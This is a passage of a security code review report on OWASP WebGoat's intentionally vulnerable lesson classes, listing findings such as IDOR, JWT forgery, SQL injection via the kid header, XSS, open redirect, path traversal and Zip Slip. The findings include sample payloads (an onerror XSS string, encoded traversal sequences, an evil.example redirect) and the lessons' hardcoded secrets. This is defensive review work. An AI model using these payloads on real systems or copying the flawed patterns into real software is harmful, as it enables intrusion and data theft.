- **Explanation**: The endpoint trusts the `userId` path variable and the submitted body's `userId`/`role`/`color` without verifying that the authenticated user (`idor-authenticated-user-id`) owns the profile being modified. An attacker (any authenticated user, or whoever reaches the endpoint) can send a `PUT` to `/IDOR/profile/<victimUserId>` with a body containing a non-matching `userId`, arbitrary `color`, and arbitrary `role` (e.g., lowering/changing a role value, which the code compares as a privilege-like threshold at lines 59–68), causing another user's profile to be overwritten with attacker-controlled values. Because `role` is written from the request, an attacker can escalate a victim's or their own role-related outcome rather than being constrained to their own profile — a broken-access-control/mass-assignment flaw. (Note: this is the intentionally vulnerable WebGoat IDOR lesson, so the weakness is by design in that teaching context; it is still a real, exploitable defect in the code as written.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

Note up front: this is OWASP WebGoat, a deliberately vulnerable training application — this file is the IDOR lesson by design. As a code review finding it is still a real, exploitable broken-access-control weakness, so it is reported below; it is not a defect to "fix" in the shipped lesson.

### [HIGH] Broken horizontal access control / IDOR via user-controlled profile id
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key); also CWE-284
- **Evidence**:
```java
@GetMapping(
    path = "/IDOR/profile/{userId}",
    produces = {"application/json"})
@ResponseBody
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
      }
```
- **Explanation**: The endpoint trusts the `{userId}` path variable and returns another user's profile (`profileToMap()`) with no server-side authorization check that the authenticated principal owns or is permitted to view that profile. Any authenticated session whose identity is "tom" can request an arbitrary userId and, for a matching target profile, receive that user's profile data. The only gates are client/session-derived (`idor-authenticated-as == "tom"` and `userId != authUserId`), which are trivially satisfied or bypassed — there is no horizontal access control before disclosure. Impact: unauthorized disclosure of another user's profile data (the lesson's intended outcome), in a non-training context potentially PII/account-data exposure. The inline comment even acknowledges the missing check.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Expired JWTs are trusted to mint fresh tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-294
- **Evidence**:
```java
      try {
        Jwt<Header, Claims> jwt =
            Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        user = (String) jwt.getBody().get("user");
        refreshToken = (String) json.get("refresh_token");
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }

      if (user == null || refreshToken == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
      }
```
- **Explanation**: The `ExpiredJwtException` branch extracts `user` from the expired token's claims and proceeds to issue brand-new (long-lived) tokens. Expiry is never enforced as a precondition — an arbitrarily expired, still-well-formed token is accepted. An attacker holding any expired access token plus any valid refresh token can exchange it for a fresh valid access token for the victim user, bypassing the token's lifetime entirely.

### [MEDIUM] Refresh tokens are not bound to a user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-863
- **Evidence**:
```java
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
      } else {
```
- **Explanation**: `validRefreshTokens` is a global flat set; a single-use refresh token is validated only by membership, not against the issuing principal. Combined with the expired-token acceptance above, any valid refresh token can be used to mint a new token for whatever `user` appears in the presented access token — a stolen refresh token is portable across users.

### [MEDIUM] Weak non-cryptographic random source for refresh tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-338
- **Evidence**:
```java
      String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: commons-lang3 `RandomStringUtils.randomAlphabetic(int)` uses `ThreadLocalRandom` (non-cryptographic, predictable) rather than `SecureRandom`. Refresh tokens — the long-lived authorization material — can be predicted/enumerated, giving an attacker the ability to forge refresh tokens and mint tokens without holding any credential.

### [MEDIUM] Issued tokens have no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69`
- **CWE**: CWE-613
- **Evidence**:
```java
      String token =
          Jwts.builder()
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
              .setClaims(claims)
              .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
              .compact();
```
- **Explanation**: No `setExpiration`/`setExpirationTime` is set, so the access token never expires (and `iat` is stamped 10 days in the future). A leaked token represents permanent, never-expiring access to the account, defeating the purpose of short-lived access credentials.

### [LOW] Hardcoded credentials and JWT signing secret in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: Both the login password and the HS512 signing key are committed in plaintext. Anyone with read access to the repository (or the deployed artifact) can forge valid HS512-signed tokens for arbitrary users and log in as `Jerry`, making the entire credential scheme and token-integrity guarantee worthless.

### [LOW] Non-atomic check-and-remove of single-use refresh tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-362
- **Evidence**:
```java
  private static final List<String> validRefreshTokens = new ArrayList<>();
```
  (used at lines 131-132)
```java
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
```
- **Explanation**: The in-memory `ArrayList` is accessed without synchronization from concurrent request threads, and the `contains`/`remove` pair is not atomic. Two concurrent requests can both pass the `contains` check and both mint new tokens from one single-use refresh token, defeating the single-use semantics.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Predictable/dictionary JWT signing key allowing offline forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
and
```
.signWith(SignatureAlgorithm.HS256, JWT_SECRET)
```
- **Explanation**: The HS256 signing key is the Base64 encoding of one of only five one-word common-English secrets chosen via a non-cryptographic `Random`. An attacker who obtains a valid token (e.g., from `GET /JWT/secret/gettoken`) can offline-brute-force the secret against the token signature in milliseconds (5 candidates), then sign arbitrary JWTs — e.g., one with `username=WebGoat` and the full claim set — and pass the `/JWT/secret` check, granting the "success" attack state / authenticated user as WebGoat. The 60-second expiry does not help since tokens are generated just-in-time.

### [LOW] Internal exception message returned to caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209
- **Evidence**:
```
return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: Raw parser/exception text (e.g., jjwt signature/validation messages, internal failure details) is reflected back to an unauthenticated caller, giving an attacker extra signal to probe/enumerate the failure modes and internal library behavior. Not directly exploitable for access, but it leaks internals to untrusted input.

Note: this file appears to be part of the intentionally vulnerable WebGoat training app, where the weak-key design is the lesson's purpose. If this code were deployed outside that training context, the HIGH finding is a concrete authentication/token-forgery weakness.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret committed to source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of hard-coded credentials)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key (`"victory"`, base64-encoded) is a compile-time constant readable by anyone with the source. An attacker can mint their own tokens — e.g., a claims set containing `admin=true` — and present it to `POST /JWT/votings`. Because the server verifies tokens with the same public constant (line 200: `Jwts.parser().setSigningKey(JWT_PASSWORD)`), the forged token is accepted. This defeats the only access control on the reset-votes endpoint. Impact: full admin functionality (voting reset) and arbitrary identity claims.

### [HIGH] Role/view authorization relies on substring containment of the username
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863 (Incorrect authorization)
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"` (line 57), so `contains()` is a substring check rather than an equality / allowlist match. Any user whose name is a substring of that string — e.g. `user=Tom`, `user=Jerry`, or even `user=` (empty string, since `"".contains()` is always true) — is granted a signed token and a `UserView`. The same flawed check is reused at line 144 (`!validUsers.contains(user)`) and line 180 (`!validUsers.contains(user)`), so a crafted or minimally-matched identity passes as a legitimate user. This is the endpoint's entire identity/authorization mechanism, so the bypass is total.

### [MEDIUM] Session cookie lacks HttpOnly, Secure and SameSite attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Insecure Cookie)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created without `HttpOnly`, `Secure`, or `SameSite`. Any XSS in the application (or a subdomain/JS-injectable context) can read the JWT via `document.cookie`, and the token then suffices to impersonate the user or, if the secret is known, an admin. Absent `Secure`, the token traverses plain HTTP; absent `SameSite`, it is attached to cross-site requests.

### [LOW] JWT issued without expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-298 (Inadequate verification of cryptographic signature — token never expires)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The issued token sets `iat` 10 days in the future and no `exp` claim. The parser (lines 141, 177, 200) never rejects expired tokens because none are set, so a stolen or forged token remains valid indefinitely. In combination with the hardcoded secret, a token obtained once is reusable forever.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL injection via untrusted `kid` JWT header in signing-key lookup

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is read directly from the caller-supplied JWT header (`header.get("kid")`) and concatenated into the SQL statement with no parameterization or sanitization. Anyone who can reach `/JWT/kid/delete` can supply a forged JWT whose `kid` header is an arbitrary string, so the SQL sent to the `jwt_keys` table is attacker-controlled. In practice this lets an attacker probe/extract the `jwt_keys` rows (e.g., via a quoted/filter-tailored payload) and, more importantly, influence which signing key the verifier resolves — undermining the token-verification step this endpoint relies on to gate the lesson's success state. It is a classic tainted-input, string-concatenated query in a security-critical path. The fix is to bind `kid` as a parameterized value (e.g., `PreparedStatement` with `?`) and treat the resolved key as untrusted rather than trusting it blindly.

Note: this file is part of WebGoat, which is an intentionally vulnerable teaching application, so this is the lesson's designed flaw rather than an accidental defect — but it is a genuine, exploitable injection in the shown code, and would be a critical/high defect in any production service.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Credentials written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```
  this.password = UUID.randomUUID().toString();
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The admin password is emitted to the log stream at construction time. Base64 encoding is not encryption — it is trivially reversible with any standard decoder, so anyone with read access to the log (log aggregators, tailing production logs, verbose monitoring dashboards, less-privileged services that consume logs) can decode the value and recover the plaintext password, then use it to authenticate as Admin via `POST /LogSpoofing/log-bleeding`. The password should never be logged, even in encoded form; secrets must be omitted from logs or protected with reversible-but-keyed encryption outside the log.

(Note: this code appears to be part of an intentionally flawed training lesson, where the logged value is the whole point of the exercise. Outside that training context it remains a concrete weakness.)

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected XSS / HTML injection via unescaped echo of user-controlled `username`
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The attacker-controlled `username` is returned verbatim through `AttackResult.output(...)` and is never HTML-escaped or encoded before rendering (the output channel renders this content as HTML in the lesson view — that is why newline is replaced with `<br/>`). The only filter is a case-sensitive `contains("<p>")`/`contains("<div>")` check, which is trivially bypassed and does not stop scriptable payloads at all. For example, a `username` of `<img src=x onerror=alert(1)>%0Aadmin` is unchanged by the filter (it contains no literal `<p>` or `<div>`), gets the newline rewritten to `<br/>`, passes the position check (`<br/>` precedes `admin`), and is emitted as `success` with the raw payload included — yielding reflected DOM/HTML injection and arbitrary script execution in the victim's browser (and same-origin session/cookie access). Likewise, `<P>`, `<p class="x">`, or `<script>` tags all bypass the filter while the resulting output is still injected into the page. Note the `password` parameter is accepted but never used — no additional handling exists for it.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Predictable, high-speed password hashing with static/short salt instead of a proper password KDF
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```java
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed with a single fast SHA-256 pass and a caller-supplied, static, short salt (`password + passwordSalt + username`), with no memory-hard/iterated key-derivation function (e.g., Argon2id, bcrypt, PBKDF2). A static salt means identical passwords across users produce correlated hashes (the per-user username contribution is predictable and non-secret), and SHA-256's low cost makes bulk offline cracking of the captured hash trivial. Anyone who obtains the derived `userHash` (e.g., via the exposed `getUserHash()`) or the underlying stored value can run fast dictionary/brute-force attacks. Note this is WebGoat's intentionally insecure training lesson, so the weakness is deliberate and documented in the source — flagging it as such.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user-listing endpoints (unauthenticated access to all users)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:54`
- **CWE**: CWE-862
- **Evidence**:
```
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: Both the HTML view (`listUsers`, lines 33–48) and the JSON service return every registered user with no authentication or authorization check. Any anonymous client can enumerate the user base (usernames, roles/attributes rendered by `DisplayUser`). The protected `users-admin-fix` variant (lines 61–74) exists specifically to demonstrate this access control; the unprotected `/access-control/users` endpoint defeats it by exposing the same data.

### [HIGH] Unprotected POST to both `users` and `users-admin-fix` allows arbitrary account creation (no authorization, mass assignment)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: Any unauthenticated client can send a JSON body that Spring binds directly to `User` and have it persisted, on both the plain and the `users-admin-fix` paths. Because the request body is mapped straight onto the entity, client-controlled fields (e.g., any role/admin flag or other mutable properties on `User`) can be set rather than server-assigned, enabling privilege escalation/unauthorized account creation. The admin-fix route is dead code for reads but equally open for writes, so the intended fix does not protect this path. The method also returns the newly created `User` object back to the caller, echoing data the client supplied (and any server-side fields) in the response.

### [LOW] No input validation or integrity checks on user creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-20
- **Evidence**:
```
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The request body is persisted without validation (empty username, malformed fields, duplicate users). Combined with the missing authorization above, this allows unauthenticated clients to create arbitrary records, pollute the user store, or force errors (the catch-all returns `null` with HTTP 200, masking failures).

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open redirect via unvalidated `url` request parameter

- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601 (URL Redirection to Untrusted Site)
- **Evidence**:
```
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The controller takes the `url` query parameter verbatim and embeds it into a Spring `ModelAndView` `redirect:` view name, producing an HTTP 302 Location header pointing at attacker-controlled input. A request such as `/OpenRedirect/realRedirect?url=https://evil.example/phish` forces the victim's browser to navigate off-site, enabling phishing and login/consent theft, credential capture, or OAuth token/state abuse where the attacker drives a trusted session's redirect. Note the source itself marks this "Intentionally vulnerable: no validation" — this is an intentional WebGoat training lesson, not an accidental bug; the finding is reported as-is because the code as shown performs an unvalidated redirect. In any production deployment, `url` must be validated against an allowlist of same-origin/trusted destinations (e.g., parse and compare hosts, reject absolute URLs and scheme-relative values like `//evil.example`) before issuing the redirect.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

The file shown is a thin delegating controller (`ProfileUpload`) whose only logic is:
- binding a multipart `uploadedFile` and optional `fullName` parameter (`ProfileUpload.java:40-42`), then delegating to `super.execute(file, fullName, username)` in `ProfileUploadBase`; and
- delegating picture retrieval to `super.getProfilePicture(username)`.

All file-handling logic (path construction, validation, storage) lives in the unseen `ProfileUploadBase` superclass; nothing in this file itself constructs paths, deserializes data, evaluates input, or sets security-relevant headers. There is no exploitable issue demonstrable from the code shown. (Note: WebGoat is a deliberately vulnerable training application; the intended lesson vulnerabilities live in the base class and the path-traversal lesson design, not in this wrapper.)

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal via unsanitized upload filename enabling arbitrary file write/overwrite
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is taken from the caller and concatenated directly into the upload path with no canonicalization, extension whitelist, or parent-directory validation. An authenticated attacker supplies a `fullName` such as `../../../../some/target.xml` and the method writes the attacker-controlled multipart content to that location. Because `createNewFile()`/copy does not restrict the destination to `uploadDirectory`, an attacker can overwrite or create files anywhere the application process can write (e.g., application resources, config files, static content in the webroot, or other user/home directories), potentially enabling further impact such as stored XSS via uploaded web resources or corruption of application configuration. The only mitigation in the file (`attemptWasMade`, `solvedIt`) is an in-lesson detection/success check, not a control that prevents the write — the file is written before any of that logic runs.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Insufficient path traversal filtering in "fixed" profile upload

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```java
  return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The "fix" only strips the literal two-dot/slash sequence `../`, which is a known-bypassable blacklist approach. An attacker submits a crafted `fullNameFix` that survives the replace, e.g. `....//` (the inner `../` is removed, leaving `../`), `..././` variants, or platform separators — `..\` and backslash-based traversal are not filtered at all, nor are URL-encoded/double-encoded variants or absolute paths. Prior to the basename check in the base class, the resulting name can still resolve outside the intended profile directory, allowing an attacker to read/overwrite files outside the sandbox (e.g., via a subsequent `getProfilePicture` fetch). The fix should instead canonicalize the resolved path and verify it stays within the base directory, and/or reduce the name to a safe basename (e.g. `new File(base, name).getCanonicalPath()` prefix check), and reject rather than rewrite unsafe input.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via percent-encoded separators bypassing the raw query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```
  var queryParams = request.getQueryString();
  if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
    return ResponseEntity.badRequest()
        .body("Illegal characters are not allowed in the query params");
  }
  try {
    var id = request.getParameter("id");
    var catPicture =
        new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

    if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
```
- **Explanation**: The filter only inspects the raw query string for literal `..` or `/`, but `request.getParameter("id")` percent-decodes the value before it is used. An attacker can pass e.g. `id=%2E%2E%2F%2E%2E%2Fpath-traversal-secret` (query string contains neither literal `..` nor `/`); `id` decodes to `../../path-traversal-secret`, so `new File(catPicturesDirectory, id + ".jpg")` resolves to `<webgoat.server.directory>/path-traversal-secret.jpg` — the protected secret file. Because the secret branch checks only the file name (`getName()`), the file is returned in full. Encoded `%2F` also yields an absolute child path (e.g. `id=%2Fetc%2Fsomething`), which makes `File` ignore the directory base entirely, allowing any readable `*.jpg` on the host to be exfiltrated (secret file returned raw, other files base64-encoded).

### [MEDIUM] Arbitrary directory listing disclosure via attacker-controlled parent
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:117`
- **CWE**: CWE-548
- **Evidence**:
```
        return ResponseEntity.status(HttpStatus.NOT_FOUND)
            .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
            .body(
                StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                    .getBytes());
```
- **Explanation**: On a missing-file branch the server echoes the names of all files in `catPicture.getParentFile()`. Because the parent directory is attacker-controlled (see above), the attacker can enumerate file/directory names and locations elsewhere on the filesystem (e.g. `../../<sensitive-dir>` with a non-existent file), leaking the presence and naming of files such as application secrets, configuration files, or other lesson data.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: unvalidated ZIP entry names cause arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
        ZipFile zip = new ZipFile(uploadedZipFile.toFile());
        Enumeration<? extends ZipEntry> entries = zip.entries();
        while (entries.hasMoreElements()) {
          ZipEntry e = entries.nextElement();
          File f = new File(tmpZipDirectory.toFile(), e.getName());
          InputStream is = zip.getInputStream(e);
          Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
        }
```
- **Explanation**: The attacker controls every ZIP entry name inside the uploaded `.zip`. `new File(tmpZipDirectory.toFile(), e.getName())` resolves the entry name against the temp directory without normalizing or rejecting `..` segments or absolute paths, and the stream is copied (with `REPLACE_EXISTING`) directly to that location. A malicious entry such as `../../profile-pictures/<username>.png` (or an absolute path) escapes the temp directory and writes attacker-controlled bytes to an arbitrary attacker-chosen path writable by the application user (overwriting profile images, configuration, or other files). This is the classic Zip Slip primitive; the subsequent `getProfilePictureAsBase64()` call confirms attacker intent is to replace on-disk profile assets.

### [HIGH] Path traversal via untrusted `getOriginalFilename()` in temp-file resolution
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
  if (!file.getOriginalFilename().toLowerCase().endsWith(".zip")) {
    ...
  } else {
    return processZipUpload(file, username);
  }
...
        var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
        FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `multipart/form-data` filenames are attacker-controlled. The only validation is `endsWith(".zip")`, which is trivially satisfied by values such as `../../target.zip` or an absolute path. `Path.resolve()` with a relative path containing `..` components (or an absolute path, which replaces the base entirely) writes the uploaded payload via `FileCopyUtils.copy(...)` to a location outside `tmpZipDirectory`. The attacker can therefore place a file with attacker-controlled contents at an arbitrary writable path, which is then opened as a ZIP and further extracted — compounding the arbitrary-write primitive.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

Note on context: this file is a lesson of WebGoat, an intentionally vulnerable training application, so its core flaw — trusting a client-supplied cookie that is decoded without any integrity check (`EncDec.decode` at line 90) — is the designed lesson and is not reported here. The items below are genuine weaknesses present in the code beyond that didactic intent.

### [MEDIUM] Reflected XSS via user-controlled cookie value echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:101`
- **CWE**: CWE-79
- **Evidence**:
```
private AttackResult cookieLoginFlow(String cookieValue) {
  ...
  if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
    }
    return failed(this)
        .feedback("spoofcookie.cookie-login")
        .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
        .build();
  }
```
with `COOKIE_INFO = "Cookie details for user %s:<br />" + COOKIE_NAME + "=%s"` (line 33-34)
- **Explanation**: `cookieValue` is fully attacker-controlled (`@CookieValue` on the incoming request) and is placed verbatim into the output string that is rendered as HTML (the format template itself embeds `<br />`). A crafted cookie value such as `<img src=x onerror=alert(1)>` (that decodes to a known username, e.g. `webgoat`) is reflected into the lesson page, allowing script execution in the app's origin.

### [MEDIUM] Hardcoded credential in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:38`
- **CWE**: CWE-798
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Real-looking passwords (including `apasswordfortom` for the `tom` attacker account) are embedded in source and committed to the repository. Anyone with repository access can authenticate as `tom` / bypass the "cheating" check of line 66-68, and any reviewer/clone also inherits them.

### [LOW] Session/auth cookie missing HttpOnly and SameSite attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```
String newCookieValue = EncDec.encode(lowerCasedUsername);
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The authenticated cookie is set with path and secure flags only — no `HttpOnly` and no `SameSite`. Because `HttpOnly` is absent, the cookie's value is readable from JavaScript (e.g., via the XSS sink above) and can be replayed to impersonate the user; without `SameSite`, the cookie is also eligible for cross-site inclusion in browsers that default to `Lax`/`None` behavior.

### [LOW] Exception message reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209
- **Evidence**:
```
  } catch (Exception e) {
    // for providing some instructive guidance, we won't return 4xx error here
    return failed(this).output(e.getMessage()).build();
  }
```
- **Explanation**: The raw exception message from `EncDec.decode()` is returned to the caller verbatim. Depending on the decoder it can disclose internal implementation details (class names, parser internals, attacker-supplied data reflected back), which aids attackers in crafting further spoof attempts. The exception should be logged server-side and a generic failure returned.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Reversible, non-cryptographic token encoding instead of authenticated encryption
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:25`
- **CWE**: CWE-326
- **Evidence**:
```java
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
```
```java
  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
